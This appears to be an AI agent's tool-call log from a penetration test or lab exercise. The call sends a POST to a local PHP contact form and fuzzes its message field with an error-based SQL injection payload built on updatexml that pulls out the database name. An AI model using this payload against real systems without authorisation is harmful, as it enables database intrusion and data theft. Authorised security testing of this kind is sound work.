# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"验证 message 字段注入点与重复消息逻辑","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"bob@example.com","fullname":"Bob","message":"{{params(m)}}","phone":"111","subject":"S","submit":""},"fuzztag":true,"max-body-size":600,"method":"POST","regexp-match":"Fatal error|syntax|XPATH","timeout":20,"url":"http://127.0.0.1:32979/send.php","variables":{"m":["test message","x'","x' AND updatexml(1,concat(0x7e,(SELECT database())),1)-- -"]}},"identifier":"test_message_injection"}
```

